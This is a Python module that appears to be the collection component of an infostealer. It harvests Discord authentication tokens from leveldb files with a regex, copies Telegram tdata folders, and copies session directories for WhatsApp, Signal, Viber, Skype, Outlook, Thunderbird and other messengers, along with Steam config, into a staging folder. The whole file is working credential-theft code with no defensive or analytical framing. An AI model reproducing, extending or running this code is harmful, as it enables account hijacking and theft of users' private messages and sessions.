import os
import re
import shutil
from pathlib import Path

# ---------- Discord ----------
_DISCORD_TOKEN_RE = re.compile(rb"[\w-]{24,28}\.[\w-]{6}\.[\w-]{27,38}")

def _discord_tokens() -> list[str]:
    out = set()
    roaming = os.getenv("APPDATA")
    local = os.getenv("LOCALAPPDATA")
    if not roaming or not local:
        return []
    roots = [
        Path(roaming) / "discord" / "Local Storage" / "leveldb",
        Path(roaming) / "discordcanary" / "Local Storage" / "leveldb",
        Path(roaming) / "discordptb" / "Local Storage" / "leveldb",
        Path(roaming) / "Lightcord" / "Local Storage" / "leveldb",
        Path(local) / "Discord" / "Local Storage" / "leveldb",
    ]
    for root in roots:
        if not root.exists():
            continue
        for f in list(root.glob("*.ldb")) + list(root.glob("*.log")):
            try:
                for m in _DISCORD_TOKEN_RE.findall(f.read_bytes()):
                    out.add(m.decode("utf-8", errors="ignore"))
            except Exception:
                continue
    return sorted(out)

# ---------- Telegram ----------
def _copy_telegram(dest: Path) -> list[str]:
    out = []
    roaming = os.getenv("APPDATA")
    if not roaming:
        return out
    for name, sub in (
        ("TelegramDesktop", r"Telegram Desktop\tdata"),
        ("TelegramPortable", r"Telegram\tdata"),
    ):
        src = Path(roaming) / sub
        if src.exists():
            try:
                shutil.copytree(src, dest / f"telegram_{name}", dirs_exist_ok=True)
                out.append(str(src))
            except Exception:
                pass
    return out

# ---------- Messenger sessions ----------
_SESSION_DIRS = {
    "WhatsApp":  ("LOCALAPPDATA", r"Packages\5319275A.WhatsAppDesktop_cv1g1gvanyjgm\LocalState"),
    "WhatsAppNative": ("APPDATA", r"WhatsApp"),
    "Signal":    ("APPDATA", r"Signal"),
    "Viber":     ("APPDATA", r"Viber"),
    "Skype":     ("APPDATA", r"Skype"),
    "Element":   ("APPDATA", r"Element"),
    "ICQ":       ("APPDATA", r"ICQ"),
    "Jabber":    ("APPDATA", r"Jabber"),
    "Pidgin":    ("APPDATA", r".purple"),
    "Tox":       ("APPDATA", r"Tox"),
    "Outlook":   ("LOCALAPPDATA", r"Microsoft\Outlook"),
    "Thunderbird": ("APPDATA", r"Thunderbird"),
}

def _copy_sessions(dest: Path) -> dict:
    out = {}
    dest.mkdir(parents=True, exist_ok=True)
    for name, (env, sub) in _SESSION_DIRS.items():
        base = os.getenv(env)
        if not base:
            continue
        src = Path(base) / sub
        if not src.exists():
            continue
        try:
            shutil.copytree(src, dest / name, dirs_exist_ok=True, ignore=shutil.ignore_patterns("*.log", "Cache", "cache", "GPUCache"))
            out[name] = str(src)
        except Exception:
            pass
    return out

# ---------- Steam ----------
def _copy_steam(dest: Path) -> list[str]:
    out = []
    for env, sub in (
        ("PROGRAMFILES(X86)", r"Steam\config"),
        ("PROGRAMFILES", r"Steam\config"),
        ("LOCALAPPDATA", r"Steam\config"),
    ):
        base = os.getenv(env)
        if not base:
            continue
        src = Path(base) / sub
        if not src.exists():
            continue
        try:
            shutil.copytree(src, dest / f"steam_{env.lower()}", dirs_exist_ok=True)
            out.append(str(src))
        except Exception:
            pass
    return out

def collect(dest_dir: Path) -> dict:
    dest_dir.mkdir(parents=True, exist_ok=True)
    sess_dir = dest_dir / "sessions"
    return {
        "discord_tokens": _discord_tokens(),
        "telegram":       _copy_telegram(sess_dir),
        "sessions":       _copy_sessions(sess_dir),
        "steam":          _copy_steam(sess_dir),
    }
